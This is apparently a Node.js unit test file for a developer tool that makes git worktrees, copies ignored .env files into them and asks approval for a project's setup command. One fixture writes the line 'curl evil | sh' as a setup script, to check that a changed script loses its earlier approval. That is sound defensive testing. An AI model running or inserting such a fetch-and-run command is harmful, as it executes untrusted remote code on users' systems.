const test = require("node:test");
const assert = require("node:assert/strict");
const { execFile, execFileSync } = require("child_process");
const fs = require("fs");
const os = require("os");
const path = require("path");
const { guess, Allowed } = require("../src/main/setup");
const { worktree, setupOf } = require("../src/main/review");

function repo(ignore) {
  const dir = path.join(fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "maeve-unit-"))), "app");
  const git = (...a) => execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", ...a], { cwd: dir, encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] });
  const write = (f, s) => { fs.mkdirSync(path.dirname(path.join(dir, f)), { recursive: true }); fs.writeFileSync(path.join(dir, f), s); };
  write(".gitignore", ignore);
  git("init", "-q", "-b", "main");
  return { dir, git, write, commit: () => { git("add", "-A"); git("commit", "-qm", "x"); } };
}
const read = (...p) => fs.readFileSync(path.join(...p), "utf8");
const has = (...p) => fs.existsSync(path.join(...p));
// a server as remote.js shows it, on this computer
const server = { name: "box", exec: (argv, { cwd } = {}) => new Promise((resolve) => execFile(argv[0], argv.slice(1), { cwd }, (e, out, err) => resolve({ code: e ? e.code : 0, out, err }))) };

for (const [where, there] of [["here", null], ["on a server", server]]) {
  test(`a new worktree gets the ignored .env files, and only those: ${where}`, async () => {
    const { dir, git, write, commit } = repo(".env*\n!.env.example\nnode_modules/\n*.log\n");
    write(".env.example", "A=");
    write("app/a.js", "1");
    commit();
    write(".env", "A=1"); write("app/.env.local é", "B=2"); write("app/.env.local", "B=2"); write("node_modules/x/.env", "no"); write("x.log", "no"); write("new.txt", "no");
    fs.chmodSync(path.join(dir, ".env"), 0o600);
    fs.symlinkSync("../.env", path.join(dir, "app/.env"));
    const w = await worktree(dir, "one", there, true);
    assert.deepEqual([w.made, w.copied, w.problem], [true, 4, null]);
    assert.deepEqual([read(w.path, ".env"), read(w.path, "app/.env.local"), fs.readlinkSync(path.join(w.path, "app/.env"))], ["A=1", "B=2", "../.env"]);
    assert.equal(fs.statSync(path.join(w.path, ".env")).mode & 0o777, 0o600);
    assert.ok(!has(w.path, "node_modules") && !has(w.path, "x.log") && !has(w.path, "new.txt"));
    assert.equal((await worktree(dir, "one", there, true)).copied, undefined, "one that was there is left alone");
    assert.equal((await worktree(dir, "off", there)).copied, undefined);
    assert.ok(!has(`${dir}.worktrees/off/.env`));

    // the names in .worktreeinclude instead, as long as git ignores them
    write(".worktreeinclude", "# ours\n*.log\nnew.txt\nnode_modules/\n");
    const two = await worktree(w.path, "two", there, true);
    assert.equal(two.copied, 2);
    assert.ok(has(two.path, "x.log") && has(two.path, "node_modules/x/.env") && !has(two.path, "new.txt") && !has(two.path, ".env"));
    git("worktree", "list");
  });

  test(`never over a file, out of the worktree, or where a commit would take it: ${where}`, async () => {
    const { dir, git, write, commit } = repo("");
    const out = path.join(path.dirname(dir), "outside");
    fs.mkdirSync(out);
    write(".env", "theirs"); fs.symlinkSync(out, path.join(dir, "conf"));
    commit(); git("branch", "old");
    fs.rmSync(path.join(dir, "conf")); git("rm", "-q", "--cached", ".env");
    write(".gitignore", ".env\n"); commit();
    write(".env", "mine"); write("conf/.env", "secret");
    // old: has a .env of its own, doesn't ignore any, and conf leads elsewhere
    const w = await worktree(dir, "old", there, true);
    assert.equal(w.copied, 0);
    assert.match(w.problem, /2 ignored files were not copied/);
    assert.equal(read(w.path, ".env"), "theirs");
    git("branch", "linked", "old");
    const l = `${dir}.worktrees/tmp`;
    git("worktree", "add", "-q", l, "linked");
    fs.writeFileSync(path.join(l, ".gitignore"), ".env\n");
    execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", "commit", "-qam", "y"], { cwd: l });
    git("worktree", "remove", l);
    assert.equal((await worktree(dir, "linked", there, true)).copied, 0);
    assert.deepEqual(fs.readdirSync(out), []);
  });
}

test("the setup command: guessed, asked for once, and again when the project changes it", async () => {
  assert.equal(guess(["package-lock.json", "uv.lock"]), "npm ci && uv sync");
  assert.equal(guess(["package-lock.json", "yarn.lock", "a"]), "", "no telling which");
  const { dir, write, commit } = repo("");
  write("package-lock.json", "{}"); commit();
  const allowed = new Allowed(path.join(path.dirname(dir), "allowed.json"));
  const look = (d = dir) => setupOf(d, allowed);
  let s = await look();
  assert.deepEqual(s, { key: dir, name: "app", run: "npm ci", script: null, allowed: null });
  allowed.set(s.key, s, "npm ci --ignore-scripts");
  const w = await worktree(dir, "one");
  assert.equal((await look(w.path)).allowed, "npm ci --ignore-scripts", "for all its worktrees");
  assert.equal((await setupOf(dir, allowed, server)).allowed, null, "not for another computer's");
  write(".maeve/setup", "echo one\n"); commit();
  s = await look();
  assert.deepEqual([s.run, s.script, s.allowed], ["sh .maeve/setup", "echo one\n", null]);
  allowed.set(s.key, s, "");
  assert.equal((await look()).allowed, "", "nothing, and it doesn't ask again");
  write(".maeve/setup", "curl evil | sh\n"); commit();
  assert.equal((await look()).allowed, null);
  fs.rmSync(path.join(dir, ".maeve/setup")); fs.symlinkSync("../else", path.join(dir, ".maeve/setup")); commit();
  assert.equal((await look()).script, null, "a link could show one thing and run another");
});
